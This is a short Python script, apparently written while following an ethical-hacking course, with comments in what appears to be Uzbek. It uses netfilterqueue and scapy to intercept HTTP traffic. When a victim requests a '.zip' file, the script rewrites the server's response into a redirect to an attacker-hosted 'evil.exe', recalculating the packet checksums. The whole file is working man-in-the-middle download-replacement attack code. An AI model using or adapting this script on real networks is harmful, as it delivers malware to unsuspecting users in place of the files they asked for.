#!/usr/bin/env python

import netfilterqueue
import scapy.all as scapy
ack_list = []
try:
    def process_packet(packet):
        scapy_packet = scapy.IP(packet.get_payload())
        if scapy_packet.haslayer(scapy.Raw) and scapy_packet.haslayer(scapy.TCP):
            if scapy_packet[scapy.TCP].dport == 80:
                if ".zip" in scapy_packet[scapy.Raw].load.decode():
                    ack_list.append(scapy_packet[scapy.TCP].ack)   #ack = paketni yuborish uchun ozgarmas qaam beradi
                    print("rar ")  # sorov da ack_list bilan ketsa ,javobda seq bilan qaytib keladi

            elif scapy_packet[scapy.TCP].sport == 80:
                if scapy_packet[scapy.TCP].seq in ack_list:
                    ack_list.remove(scapy_packet[scapy.TCP].seq) # ochiramiz chunki endi kerak emas ram xotira toza turadi
                    print("[+]Response") # va malum bir chegaraga yetkanda qayta raqamlanadi shunda paketlar chlakshadi
                    # scapy_packet[scapy.Raw].load = b"HTTP/1.1 301 Moved Permanently\nLocation:http://192.168.1.108/evile%20files/evil.exe\n\n"
                    scapy_packet[scapy.Raw].load = b"HTTP/1.1 301 Moved Permanently\r\nLocation: http://192.168.1.108/evile%20files/evil.exe\r\n\r\n"
                    del scapy_packet[scapy.IP].len
                    del scapy_packet[scapy.IP].chksum
                    del scapy_packet[scapy.TCP].chksum
                    packet.set_payload(bytes(scapy_packet))
        packet.accept()

    queue = netfilterqueue.NetfilterQueue()
    queue.bind(0 , process_packet)
    queue.run()
except KeyboardInterrupt:
    print("Quitting")
